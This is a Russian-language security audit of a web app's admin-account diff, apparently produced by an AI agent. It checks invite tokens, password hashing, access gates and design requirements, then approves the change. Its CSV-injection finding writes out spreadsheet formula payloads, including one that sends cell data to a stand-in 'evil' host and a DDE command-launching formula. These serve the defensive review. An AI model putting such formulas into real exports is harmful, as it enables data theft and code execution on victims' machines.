# 13 · Security-вердикт по diff'у эпика (инвайты + именные учётки + «Деньги» + инструментовка)

Дата: 2026-09-07. Ветка `main`, незакоммиченное рабочее дерево (43 изменённых + ~40 новых файлов).
Режим: HARD RULE #1 security-gate на diff'е (не закрытие спринта). Skill:
`engineering-skills:senior-security` (STRIDE по элементам, OWASP A01/A02/A03/A07, crypto-паттерны).
Метод: конформанс-чек против `05-security-design.md` (R-1…R-61) + свободный поиск за списком.
Прогон тестов на изолированной инфре (`swap_test_inv`, Valkey db 3):
`test_admin_accounts.py + test_password_hash.py + test_admin_passkey.py` → **62 passed, 14.3 s**.

### Skill applied: engineering-skills:senior-security

- **STRIDE / поток «ссылка инвайта»** (I, E): токен 256 бит, только во фрагменте URL и в теле POST,
  в БД sha256, одноразовость через `UPDATE … WHERE used_at IS NULL … RETURNING` внутри той же
  транзакции, что и создание учётки. Гонка проверена тестом на 8 параллельных accept. Класс H-1
  из дизайн-ревью закрыт полностью.
- **A07 / crypto**: scrypt из stdlib (без новой зависимости), `n=2^15,r=8,p=3,maxmem=64 MiB` явно,
  самоописывающий формат с потолками на параметры из БД (защита от OOM через подменённую строку),
  `hmac.compare_digest`, dummy-hash на неизвестный логин, `to_thread` + `Semaphore(4)`. Один 401 на
  три исхода, окно на логин считается и для несуществующих. Классы H-2/H-3 закрыты.
- **A01 / гейт**: `ENROLL_ALLOWLIST` — точное множество `(method, path)`; `HEAD` (Starlette
  добавляет его к GET автоматически) в allowlist не входит → fail-closed 403, не обход. Супер-путь
  D-87 не тронут; `tv` теперь у всех админ-токенов, legacy-токены без `tv` доживают ≤ 12 ч и
  гасятся jti-денайлистом как раньше.
- **A03 / CSV**: единственная новая поверхность инъекции — экспорт «Денег» в Excel без
  нейтрализации формул (M-1 ниже).

---

## Findings

| # | Severity | Где | Что | Repro | Fix |
|---|---|---|---|---|---|
| M-1 | **MEDIUM** | `backend/app/services/money_tables.py:449-456` (`_cell`), потребители `:470-568` | **CSV-инъекция (CWE-1236).** `title` (≤120) и `comment` (≤2000) — свободный текст модератора; в CSV с `;`, BOM и CRLF, который русский Excel открывает двойным кликом без мастера. Ячейка `=HYPERLINK(...)`, `=cmd\|'/C calc'!A0`, `@SUM(...)`, `+1+1` исполняется как формула. Атакующий — любой модератор (в т.ч. приглашённый), жертва — владелец, открывающий `swap-*.csv`. | `POST /admin/money/acquisition {"spent_on":"2026-09-01","channel":"vk_ads","title":"=HYPERLINK(\"https://evil/?\"&A1;\"x\")"}` → `GET /admin/money/acquisition/export.csv` → открыть в Excel | В `_cell`: `if isinstance(value, str) and value.lstrip()[:1] in "=+-@\t\r": return "'" + value`. Числа через эту ветку не проходят (они `int/float`), поэтому отрицательные/`-` не пострадают. Тест: строка с `=` в CSV начинается с `'=`. |
| M-2 | **MEDIUM** | `frontend-admin/nginx.conf` (нет `add_header Content-Security-Policy`); `index.html:10` | **R-53 выполнен наполовину.** `<meta referrer=no-referrer>` есть, CSP — нет. Это pre-existing долг D-50, но эпик добавил две новые причины закрыть его: страница с токеном во фрагменте и bearer в `localStorage` (R-55: XSS = 12 ч сессии). Смягчение `tv`-отзыва работает только если владелец заметил. | Любой stored/DOM XSS в SPA → `localStorage.swap_admin_token` → полный доступ до 12 ч | В `nginx.conf` в `server {}`: `add_header Content-Security-Policy "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; connect-src 'self' https://<API>; img-src 'self' data: https://<S3>; frame-ancestors 'none'; base-uri 'none'" always; add_header X-Frame-Options DENY always; add_header X-Content-Type-Options nosniff always;` (проверить `style-src` под scoped-стили Vite — при сборке они уходят в файл, `unsafe-inline` может не понадобиться). |
| M-3 | **MEDIUM** | `backend/app/api/deps.py:169-198` (`get_current_user`), `backend/app/api/users.py:609` (`DELETE /users/me`), `services/account_service.py:113` | **R-60 не взят даже как запись в TECHDEBT (07: «не берём сейчас»), а инвариант R-21 ломается одним запросом.** Токен именной учётки — обычный `access`; `get_current_user` принимает его на всех пользовательских ручках. Приглашённый админ (даже с `amr=[pwd]`, до ключа) может дёрнуть `DELETE /users/me` своим токеном → `users.deleted_at` на строке `admin:*` → `account_deleted` 403 на всё, включая `/admin/me` и `/admin/logout`; `enable`/`reset` этого не снимают (трогают только `admin_accounts`). Псевдонимизацию R-21-гард держит, но учётка мертва навсегда, чинить руками в БД. Плюс тем же токеном можно выдать себе согласия (`/users/me/*-consent`) и публиковать вещи от админ-строки (R-57 не взят). Не эскалация — самострел и обход модели «оператор ≠ пользователь». Для посевных токенов такой путь уже закрыт `_SEED_FORBIDDEN_*`; для CRM-токенов — нет. | `curl -X DELETE /users/me -H "Authorization: Bearer <crm-token>"` | Минимально (1 строка) в `account_service.delete_account` или в `get_current_user`: `if is_admin_phone(user.phone) and not request.url.path.startswith("/admin"): raise AppError("forbidden", …, 403)`. Полноценно — клейм `aud:"crm"` в `create_admin_access_token` + отказ в `get_current_user` вне `/admin` (R-60). Как минимум — запись в `docs/TECHDEBT.md`. |
| L-1 | LOW | `backend/app/api/admin.py:662-671` (`register/finish`) | R-27 сделан только на фронте (`PasskeyEnrollPage.vue:53`: `auth.logout()` → jti-денайлист). Серверно первый ключ приглашённой учётки не гасит сессию `amr=[pwd]`. Если beacon не дошёл (закрыли вкладку, сеть), токен живёт до 12 ч и по allowlist может завести ещё один ключ (`register/begin|finish` разрешены и в ветке «ключи есть, webauthn нет»). Дизайн R-26 это допускает осознанно; отмечаю как belt-and-braces. | Сохранить токен после accept, зарегистрировать ключ, не логаутиться, снова `POST /admin/passkeys/register/begin` тем же токеном → 200 | В `passkey_register_finish`: если `by_user_id(session, user.id)` не None и `count_keys(...) == 1` после регистрации → `bump_token_version` (или `redis.set(admin_revoked_key(jti))` текущего токена). |
| L-2 | LOW | `backend/app/services/money_monthly.py:95-101, 122-135` | `GET /admin/money/summary?month=0001-01` → `OverflowError`, `?month=9999-12` → `ValueError` → 500 (только модератор, без утечки, но 500 вместо 422; `_validation_error` не задействован, `_log.exception` со стеком). | `curl "/admin/money/summary?month=0001-01"` | В `parse_month`: `if not 2020 <= parsed.year <= 2100: raise AppError("invalid_month", …, 422)`. |
| L-3 | LOW | `backend/app/schemas/admin_accounts.py:42-52` (`InviteCreateIn.label`) | R-10 (SHOULD): ≤ 60 есть; запрет телефона/почты — только подсказка на фронте (`AdminsPage.vue:196`). `label` уходит в `admin_audit_log.reason` на 3 года. | `POST /admin/invites {"label":"+79991234567"}` → 201 | `if re.search(r"\d{7,}\|@", v): raise ValueError("Имя человека, не контакт.")`. |
| L-4 | LOW | `backend/app/api/ops.py:102-119` (`/admin/logs/services`, `/admin/logs/dump` под `ModeratorUser`) | R-42 (SHOULD, решение владельца) не взят: приглашённый оператор с ключом читает дамп логов хоста, включая логи чужих проектов (D-87). До эпика это был один человек; теперь — любой, кого пригласили. | войти именной учёткой с ключом → `GET /admin/logs/dump` → 200 | `_mod: SuperAdminUser` на обе ручки + `DELETE /admin/seed-accounts/{id}`, `DELETE /admin/notify-targets/{id}`, `BILLING_ADJUST` (список из R-42). Требует решения владельца (07). |
| L-5 | LOW | `backend/app/core/errors.py:103-110`, `services/quota_hits.py:56-62` | Каждый 429/402 с `user_id` даёт INSERT (ON CONFLICT DO NOTHING) после ответа. Ничем сверх существующих окон не ограничено: человек, упёршийся в квоту, каждым запросом делает round-trip в БД. Жизненный цикл сессии корректен (своя фабрика, `async with … session.begin()`, исключения только в лог, сессия запроса в откате не задействована) — утечки нет. | спам `POST /vision/detect` после капа | Ничего срочного; если станет заметно — Valkey-маркер `qh:{user}:{feature}:{day}` перед INSERT. |
| L-6 | LOW | `backend/alembic/versions/c4d5e6f7a8b9_admin_accounts_invites.py:118-127` | Downgrade корректен по порядку (invites → accounts → CHECK), enum-значения остаются (задокументировано). Но строки `users` с `phone LIKE 'admin:%'`, `is_moderator=True` остаются сиротами без пути входа. С D-112 (откат не поддерживается) — приемлемо. | `alembic downgrade a2b3c4d5e6f7` | Комментарий в downgrade: «строки admin:* остаются; удалять руками». |
| L-7 | LOW | `backend/app/services/admin_account_service.py:216, 261` | `preview` проверяет `expires_at` по часам приложения (`datetime.now`), `accept` — по `func.now()` БД. При рассинхроне часов preview может сказать «валидно», accept — 404. Без последствий для безопасности (accept — единственный источник правды). | — | `preview_invite` тоже через `func.now()` в WHERE. |

CRITICAL: **0**. HIGH: **0**.

---

## Ответы на вопросы вне списка R-N

| Вопрос | Ответ | Где смотрел |
|---|---|---|
| Токен/пароль/хеш в логах | Нет. Единственные новые строки: `admin login login=<sha256[:8]> ip=… outcome=…` и `admin invite accepted account=… user=… ip=…`. Обработчик 422 пишет только `loc`+`type`, `input` не трогает; сообщение политики пароля не эхо-ит пароль. Тест `test_token_never_appears_in_logs` (caplog DEBUG по всем логгерам) + `test_policy_error_does_not_echo_password`. | `admin.py:559-569`, `admin_accounts.py:176-178`, `errors.py:124-143` |
| Тайминг на логине | Порядок одинаков: rate-limit → один `SELECT … JOIN` → scrypt (реальный/dummy) → сравнение. Dummy-хеш с теми же параметрами; `password_hash IS NULL` (после reset) тоже идёт через dummy. Асимметрия только после успеха (rehash-UPDATE, `count_keys`) — оракула существования нет. Тест `test_login_failures_are_identical_and_scrypt_always_runs`. | `admin_account_service.py:393-427` |
| Гонка accept | `UPDATE … WHERE token_hash=… AND used_at IS NULL AND revoked_at IS NULL AND expires_at>now() RETURNING` под READ COMMITTED: второй UPDATE ждёт лок строки, перечитывает WHERE, получает 0 строк → 404. `login_taken` (pre-check и `IntegrityError`) поднимается ВНУТРИ `session.begin()` → откат вместе с `used_at`, инвайт не сгорает. Тесты: 8 параллельных → ровно один 201; `test_login_taken_409_does_not_consume_invite`. | `admin_account_service.py:253-327, 344-381` |
| Rate-limit и `TRUST_PROXY_HEADERS` | Pre-existing H-6 (warn, не fatal) — не изменилось. Новые окна спроектированы устойчиво к подмене XFF: окно на логин (`sha256(login)[:16]`, 10/900 с) и глобальное окно accept (30/300 с) от IP не зависят → перебор конкретного логина и DoS через scrypt ограничены даже при спуфинге. Preview — только per-IP → при спуфинге неограничен, но токен 256 бит, перебор по хешу невозможен. | `ratelimit.py:36-63`, `admin.py:545-556`, `admin_accounts.py:126-165` |
| IDOR на `/admin/money/*` | Строки глобальные по дизайну (таблицы владельца, не пользователей); `created_by` не отдаётся наружу; ПД пользователей в этих таблицах нет — только даты, суммы, счётчики и свободный текст модератора. `GET`/`PATCH`/`DELETE` по `row_id` любому модератору — соответствует 07. | `schemas/admin_money.py`, `money_tables.py:195-233` |
| CSV-экспорт | Содержимое — те же строки, что на экране; секретов нет. Нейтрализации формул нет → **M-1**. `Content-Disposition` с фиксированным именем, инъекции в заголовок нет. | `admin_money.py:41-46`, `money_tables.py:449-568` |
| Mass-assignment в PATCH | Схемы закрыты (pydantic `extra=ignore`), `model_dump(exclude_unset=True)`, `setattr` только по ключам схемы; `id`, `created_by`, `created_at` в схемах отсутствуют. `AcquisitionSpend(**data.model_dump(), created_by=mod.id)` — только поля `AcquisitionRowIn`. `MoneySettingsIn.capital_rub: int>0 \| None`. | `money_tables.py:198, 214-224, 290-298, 416-424` |
| `BackgroundTask` в `errors.py` | Своя фабрика (`quota_hits._sm()`), `async with sm() as session, session.begin()` — закрывается всегда; исключения → лог. Сессия запроса (возможно в откате) не задействована. Ленивый импорт не создаёт цикла. Утечки нет; см. L-5 про объём записей. | `errors.py:103-110`, `quota_hits.py:29-62` |
| Alembic downgrade | Оба `downgrade()` в правильном порядке FK; enum-значения остаются (задокументировано); `ADD VALUE IF NOT EXISTS` отдельными `op.execute`, значения в той же транзакции не используются (PG16 допускает). См. L-6. Замечание BE-A о dev-БД со штампом D-137 — эксплуатационное, к безопасности не относится. | `c4d5e6f7a8b9:106-127`, `a2b3c4d5e6f7:158-169` |
| Regression `tv` для старых 12-часовых токенов | Токены без `tv` (выданы до выката) → `decode_access_claims` даёт `None` → проверка пропускается (`deps.py:193`) → работают до `exp`; `/admin/logout` (jti) их по-прежнему гасит. `disable` есть только у приглашённых учёток, у которых legacy-токенов быть не может (учётки появляются после выката). Для приглашённых — двойной замок: bump `tv` + `disabled_at` в `get_moderator` (`deps.py:255`). Супер-путь: `tv` берётся из `users.token_version` строки `ADMIN_USER_ID`; никто её не бампает → старые и новые токены равноправны. Тест `test_super_password_path_is_unchanged_and_carries_tv`. | `security.py:303-312`, `deps.py:189-194, 253-256` |
| Allowlist — точность | `(request.method, request.url.path)` — query не входит в `path`; `/admin/me/` → Starlette `redirect_slashes` 307 на канонический путь ДО зависимостей; `HEAD` (авто у GET) → не в allowlist → 403 fail-closed; `OPTIONS` обрабатывает CORS-middleware до роутинга, до `get_moderator` не доходит; матчинг регистрозависимый; percent-encoding декодирует сервер до `scope["path"]` одинаково для роутинга и для проверки. Обхода нет. | `deps.py:212-220, 257` |
| CORS/CSP страницы инвайта | CORS — фиксированный список (`localhost:5173/5174/8081/19006`, `swapswap.ru`, `www`), `*` нет; preview/accept — POST JSON → preflight → только разрешённый origin. Страница `/invite` живёт на том же origin, что SPA. CSP отсутствует → **M-2**. | `config.py:1108-1115`, `main.py:225-226` |
| Приглашённый без ключа → `/admin/logs/dump`, seed-токен | Обе ручки под `ModeratorUser` → `get_moderator` → строка в `admin_accounts` есть → `count_keys==0` → путь не в allowlist → **403 `passkey_enrollment_required`**; при ключах и `amr=[pwd]` → 401. Тест `test_gate_without_keys_allows_only_enrollment` бьёт именно в `GET /admin/logs/dump` и `POST /admin/seed-accounts/{id}/token`. С ключом — доступ есть (см. L-4/R-42). | `deps.py:249-267`, `ops.py:117-119` |
| Новые зависимости | Нет: scrypt — `hashlib` (OpenSSL), WebAuthn — существующий стек. License-гейт не требуется. | `security.py:8-21` |

---

## Конформанс R-1…R-61

Статусы: **C** — CONFORMS · **D** — DEVIATES (обоснование принято, если не сказано иное) · **P** — PARTIAL · **N** — NOT TAKEN (SHOULD, зафиксировано в 07/09) · **—** N/A.

| R | Тег | Статус | Evidence |
|---|---|---|---|
| 1 | MUST | C | `secrets.token_urlsafe(32)` — `admin_account_service.py:155` |
| 2 | MUST | C | в БД `sha256` `:158,62-63`; `InviteOut` без токена/хеша `schemas/admin_accounts.py:65-77`; тест `test_invites_are_super_only_and_list_never_returns_token` |
| 3 | MUST | C | `POST /admin/invites/preview\|accept` с токеном в теле `admin_accounts.py:121,145`; FE — фрагмент + `replaceState` `InviteAcceptPage.vue:45-47`; ссылка `/invite#<token>` `AdminsPage.vue:40-42` |
| 4 | MUST | C | grep по `_log`/`logging` в новом коде — токена нет; тест `test_token_never_appears_in_logs` |
| 5 | MUST | C | `admin_invite_ttl_hours=72` (`config.py`, `ge=1`); `:160` |
| 6 | MUST | C | `admin_account_service.py:253-270`; тест `test_concurrent_accepts_create_exactly_one_account` |
| 7 | MUST | C | `revoked_at` в модели/миграции; `revoke_invite` `:177-200` под `SuperAdminUser` `admin_accounts.py:107-115`; аудит `ADMIN_INVITE_REVOKED` |
| 8 | MUST | C | один `invite_invalid` 404 `:56-59,216-222,270,298`; preview отдаёт `label, expires_at` (+`login` только на re-enroll, +`consent_version` — отступления 4/11 из 09, приняты); имя пригласившего не отдаётся; тест «тела побайтно равны» |
| 9 | MUST | C | `enforce` ДО любой БД-работы `admin_accounts.py:126-135,150-165`; ключи `rl:invite:preview:ip`, `rl:invite:accept:ip`, `rl:invite:accept:all` 10/300 и 30/300 |
| 10 | SHOULD | P | ≤ 60 — `schemas/admin_accounts.py:44`; проверки на контакт нет (L-3) |
| 11 | MUST | C | `hash_password_async`/`verify_password_async` — `to_thread` под `Semaphore(4)` `security.py:135-158`; тесты `test_event_loop_stays_responsive_under_login_storm`, `test_concurrency_is_bounded_and_loop_stays_free` |
| 12 | MUST | C | `n=2^15,r=8,p=3,dklen=32,maxmem=64 MiB` `security.py:37-41,69-78`; соль 16 байт `:84`; формат `scrypt$ln=…` `:86`; парсится с потолками `:89-100`; `hmac.compare_digest` `:114` |
| 13 | SHOULD | C | `needs_rehash` `security.py:117-123`; применяется `admin_account_service.py:421-426` |
| 14 | MUST | C | `check_password_policy` `security.py:161-175` (12–128 после NFKC, не содержит логин, ≠ display_name); в схеме `schemas/admin_accounts.py:114-120`; тест `test_policy_error_does_not_echo_password` |
| 15 | SHOULD | N | блок-лист паролей не взят (07) |
| 16 | MUST | C | `normalize_login` `schemas/admin_accounts.py:20-36`: lower, `^[a-z0-9_.-]{3,32}$`, не из одних цифр, `RESERVED_LOGINS` |
| 17 | MUST | C | `AdminLoginIn.login: str \| None` `schemas/admin.py`; ветка без `login` — прежний путь `admin.py:487-528` (+`tv`); один `401 invalid_credentials` `:556-560` |
| 18 | MUST | D (принято) | `dummy_hash()` — `functools.cache`, лениво, не при импорте (09 отступление 1); порядок веток одинаков `admin_account_service.py:393-420`; тест со шпионом на `verify_password_async` |
| 19 | MUST | C | окно `rl:adminlogin:login:{sha256[:16]}` 10/900 для любого логина `admin.py:545-556`, `config.py`; тест `test_per_login_window_counts_unknown_logins_too` |
| 20 | MUST | C | `_create_account` `admin_account_service.py:344-360`: `admin:{login}`, `is_moderator=True`, `is_seed=False`, `public_hidden=True`, все согласия False, гео NULL; `IntegrityError` → 409 |
| 21 | MUST | C* | `pseudonymize_phones` `not_like('admin:%')` `retention.py:304-307`; сервис `deleted_at` не ставит; тест `test_pseudonymize_phones_skips_admin_rows`. *Оговорка M-3: сам оператор может поставить себе `deleted_at` через `DELETE /users/me` |
| 22 | SHOULD | P | `ck_users_admin_phone_is_moderator` `user.py:40-42`, миграция `:111-115`; CHECK на `seed:%` не добавлен (09 отступление 8 — принято, инвариант держит существующий `ck_users_seed_not_moderator`) |
| 23 | MUST | C | `ondelete="RESTRICT"` `admin_account.py:35-37`, миграция `:42-47`; ручки удаления учётки нет |
| 24 | MUST | C | `is_superadmin` проверяется в re-enroll `:305`, disable `:463`, enable `:490`, reset `:519`; новая учётка — всегда новый `user_id` |
| 25 | MUST | C | `GET /admin/me` `admin_accounts.py:254-273`: `user_id, display_name, login, is_superadmin, mfa_required, passkeys_enabled_count, amr` (+`must_enroll_passkey`, отступление 12) |
| 26 | MUST | C | `get_moderator` `deps.py:223-267`: порядок `is_moderator` → jti → `admin_accounts` → `disabled_at` → `count_keys`/allowlist → `amr`; `ENROLL_ALLOWLIST` — ровно пять `(method,path)` `:212-220`; коды 403/401 как в R-26; тесты (а)–(г) `test_gate_without_keys_allows_only_enrollment`, `test_gate_with_keys_requires_webauthn_regardless_of_flag`, `test_super_path_d87_unchanged_with_zero_keys` |
| 27 | MUST | C | FE: `registerFinish` → `auth.logout()` → `/login?enrolled=1` `PasskeyEnrollPage.vue:50-54`; `amr=[pwd,webauthn]` из регистрации не минтится. Серверного bump'а нет — L-1 |
| 28 | MUST | C | для приглашённых `WEBAUTHN_REQUIRED` не читается `deps.py:253-266`; `_require_passkey_factor` — только `acct is None` `:250-252` |
| 29 | MUST | C | `passkeys/{id}/disable` → `ensure_not_last_key` только для приглашённых `admin.py:690-691`, `admin_account_service.py:548-562` (409 `passkey_last_one`); `DELETE` — существующее правило H-5 `delete_key` (строже R-29, 09 отступление 7); тест `test_invited_cannot_disable_or_delete_last_key` |
| 30 | MUST | C | `reset_account` `admin_account_service.py:505-545`: ключи `disabled_at`, `password_hash=NULL`, bump `tv`, инвайт с `account_id`, аудит `ADMIN_ACCOUNT_RESET`, одна транзакция; тест `test_reset_disables_keys_clears_password_and_reenrolls_same_user` |
| 31 | MUST | C | `admin_invites.account_id` nullable; accept re-enroll не создаёт `User`, меняет пароль, снимает `disabled_at` `:295-321`; preview отдаёт логин read-only `:218-223` |
| 32 | MUST | C | `verify/begin` и `verify/finish` → `is_disabled` до выдачи `admin.py:603-605, 620-622`; тест `test_pending_token_path_checks_disabled_at` |
| 33 | SHOULD | C | `ops._is_moderator` отказывает при stale `tv` и `disabled_at` `ops.py:45-54`; второй фактор не требует (M-12) |
| 34 | MUST | C | `create_admin_access_token(user_id, *, token_version, with_passkey)` `security.py:224-247`; `tv` в супер-пути `admin.py:524-528`, `verify/finish` `:638-642`, accept `admin_accounts.py:181`, login-with-login `admin.py:571-573`; stale-комментарии убраны |
| 35 | MUST | C | `disable_account`: `disabled_at` + bump `tv` в одной транзакции `:451-476`; belt-and-braces в `get_moderator` `deps.py:255-256`; тест `test_disable_kills_live_session_and_enable_restores_login` |
| 36 | MUST | C | супер-строку отключить нельзя `:463`; `enable` супер-only, без bump'а `:479-502`; «отключить себя» приглашённому недоступно (все ручки `SuperAdminUser`) |
| 37 | SHOULD | — | TTL 12 ч оставлен (не блокер) |
| 38 | MUST(если делается) | N | смена пароля не делается; путь = reset супером (09 отступление 10). **Запись в DECISIONS.md ещё не сделана** — сделать при закрытии эпика |
| 39 | MUST | C | `is_superadmin`: `is_moderator and admin_user_id > 0 and id == admin_user_id` `admin_account_service.py:50-53`; `SuperAdminUser = Depends(get_superadmin)` поверх `get_moderator`, 403 `deps.py:291-297`; роль в токен не кладётся |
| 40 | SHOULD | C | `warnings.warn` при `admin_password` и `admin_user_id <= 0` `config.py:1237-1248` (виден в прогоне тестов) |
| 41 | MUST | C | `POST/GET /admin/invites`, `revoke`, `GET /admin/accounts`, `disable\|enable\|reset` — все `SuperAdminUser` `admin_accounts.py:91-115, 189-248`; тест «приглашённый → 403» |
| 42 | SHOULD | N | решение владельца; последствие — L-4 |
| 43 | MUST | C | нет ручек на своё `mfa_required`/`disabled_at`; `passkeys/*` скоупятся `user_id=user.id`; инвайты — супер-only |
| 44 | MUST | C | шесть значений `AdminAuditAction` `enums.py`; миграция `ADD VALUE IF NOT EXISTS` ×6; все `audit_service.record` в той же транзакции с `moderator_ip`; `ADMIN_ACCOUNT_CREATED` c `moderator_id` = новая учётка, `reason=invite:{id}` `:284-294`; re-enroll → `ADMIN_ACCOUNT_ENABLED` `reason=re-enroll invite:{id}` (09 отступление 3 — принято) |
| 45 | MUST | C | `reason` — только `label` или `invite:{id}`; токена/пароля/хеша нет ни в одном `record` |
| 46 | SHOULD | C | строка app-лога `admin login login=<sha256[:8]> ip=… outcome=…` `admin.py:559-569`; `last_login_at/ip` через `touch_login` на `verify/finish` и `ok_enroll`; в `AccountOut` |
| 47 | SHOULD | P | `display_name` — поле бэка; UI-join по `moderator_id` отложен (07) |
| 48 | MUST | C | `router.ts:51` — точное `to.path === '/invite'`; `boot()` читает `location.hash`, `replaceState(null,'','/invite')` до первого запроса `InviteAcceptPage.vue:45-47`; preview/accept с `noAuth` `admins.ts`, `client.ts:50-64` |
| 49 | MUST | C | токен — `ref` компонента, обнуляется после accept `:129`; `localStorage`/`sessionStorage` в странице не используются |
| 50 | MUST | C | `/invite`: `autocomplete="username"` `:207`, `new-password` ×2 `:235,250`, `type=password`; `/login`: `username` `:134` + `current-password` `:143`; консольного логирования нет (grep) |
| 51 | MUST | C | `auth.acceptSession(token, mustEnroll=true)` → `router.replace('/enroll-passkey')` `InviteAcceptPage.vue:134-135`; гард редиректит всё остальное `router.ts:68`; оболочка скрыта `App.vue showShell`; бэк — 403 (R-26) |
| 52 | MUST | C | `navigator.clipboard.writeText` + readonly `<input>` fallback `AdminsPage.vue:84-94, 318-321`; показ один раз в `<dialog>`; текст «72 часа, одноразовая, отправь лично» `:314-317`; в таблице только статус |
| 53 | SHOULD | P | `<meta name="referrer" content="no-referrer">` `index.html:10` — есть; CSP в `nginx.conf` — нет (M-2) |
| 54 | N/A | — | кук не добавлено (только bearer в заголовке) — подтверждено `client.ts` |
| 55 | принято | — | bearer в `localStorage` (`auth.ts:71`) — как в D-50 |
| 56 | MUST | C | `or target.is_moderator` в 404-ветке `users.py:151, 203`; тест `test_public_profile_and_items_404_for_admin_row` |
| 57 | SHOULD | N | лента/избранное не фильтруют `owner.is_moderator` (07) — связано с M-3 |
| 58 | MUST | C | `money.report()`/`_active_30d` `.where(User.is_moderator.is_(False))` `money.py:409, 645`; `analytics.py:309, 370` `AND u.is_moderator = false`; `money_monthly._excluded_users` `:150-155`; тест в `test_money_report.py` переписан |
| 59 | SHOULD | C (вариант) | «Люди» прячут `admin:%` под тумблером `?seed=true` `admin_user_service.py:210` (09 отступление 9) |
| 60 | SHOULD | N | техдолг не записан — см. M-3 |
| 61 | MUST | C | 21 тест в `test_admin_accounts.py` + 11 в `test_password_hash.py` покрывают весь список R-61 (гонка, логи, 4 состояния, 401×3 + dummy, loop, allowlist а–г, последний ключ, disable → 401, D-87 регрессия, pseudonymize, публичный профиль, `money.report()`, список без токена). Прогон: **62 passed** (вместе с `test_admin_passkey.py`) |

Сводка: 44 CONFORMS, 1 DEVIATES (принято), 5 PARTIAL (все SHOULD или задокументированы), 6 NOT TAKEN
(все SHOULD/условные, зафиксированы в 07/09), 3 N/A. **Ни одного MUST в статусе MISSING.**

---

## Security review (формат sprint-таблицы)

| Check | Result | Note |
|---|---|---|
| Auth/Authz | PASS | супер-предикат явный, allowlist точный, `tv` у всех админ-токенов, `disabled_at` — двойной замок; R-42 не взят (L-4) |
| Input validation | PASS | логин/пароль/label/токен ограничены; PATCH-схемы закрыты; `month` — L-2 (500 на мусор, не уязвимость) |
| DB / Prisma→SQLAlchemy | PASS | без сырого SQL с интерполяцией (`to_char`/`timezone` с константами, параметры через bind); одноразовость и создание учётки в одной транзакции; `IntegrityError` → 409 внутри транзакции |
| Secrets / Crypto | PASS | scrypt с явными параметрами и потолками, `compare_digest`, dummy-hash, семафор; в логах — только `sha256[:8]` логина; новых секретов в env нет (`admin_*` — числа и версия текста) |
| CSRF / CORS / Cookies | PASS | bearer-only, кук не добавлено; CORS — фиксированный список; CSP отсутствует (M-2, SHOULD) |
| STRIDE на новые трасты | PASS | S: identity только из JWT/токена инвайта; T: инвайт одноразов атомарно; R: шесть audit-действий с IP; I: `/users/{id}/public` 404, отчёты без админов, preview без имени пригласившего; D: окна + семафор; E: `mfa_required` не выключается ни одной ручкой |
| SWAP-specific | PASS | `admin:*` вне `money.report()`/когорт/«Людей»; `pseudonymize_phones` их не трогает; баллы не задеты |
| Frontend | PASS | нет `v-html`, нет `console.*` с секретами, токен только в памяти компонента, autocomplete по R-50; `no-referrer`; CSV-инъекция — на бэке (M-1) |

---

## Вердикт

**security approve** — 0 CRITICAL, 0 HIGH в scope diff'а. Дизайн-требования 05 выполнены: все
MUST либо CONFORMS, либо отклонение обосновано и принято (09 отступления 1–12).

Условия к следующей итерации (не блокируют этот diff, но M-1 стоит закрыть до первого реального
экспорта CSV владельцем, а M-3 — до первого реального инвайта):

1. **M-1** — `_cell()` в `money_tables.py`: префикс `'` для строк, начинающихся с `= + - @ \t \r`.
2. **M-3** — одна строка в `account_service.delete_account`/`get_current_user`: отказ для
   `is_admin_phone(user.phone)` вне `/admin`; запись R-60 в `docs/TECHDEBT.md`.
3. **M-2** — CSP + `X-Frame-Options` + `nosniff` в `frontend-admin/nginx.conf` (дежурная правка Coolify-образа; помнить, что nginx.conf доезжает через Dockerfile, а не compose).
4. L-1…L-3 — по одной строке каждое, удобно сделать вместе с п.1.
5. Документация при закрытии эпика: амендмент D-113 (6 действий), R-38 «смена пароля = reset», отступления 2–5 из 09, R-42 как открытое решение владельца.

Эксплуатационные предпосылки перед первым инвайтом (не находки, напоминание из 09/11):
`ADMIN_USER_ID > 0` (иначе супер-ручки недостижимы — fail-closed), `WEBAUTHN_RP_ID`/`WEBAUTHN_ORIGINS`
на проде (иначе enrollment падает немым `SecurityError`, и приглашённый застревает без доступа —
тоже fail-closed, но с плохим UX).
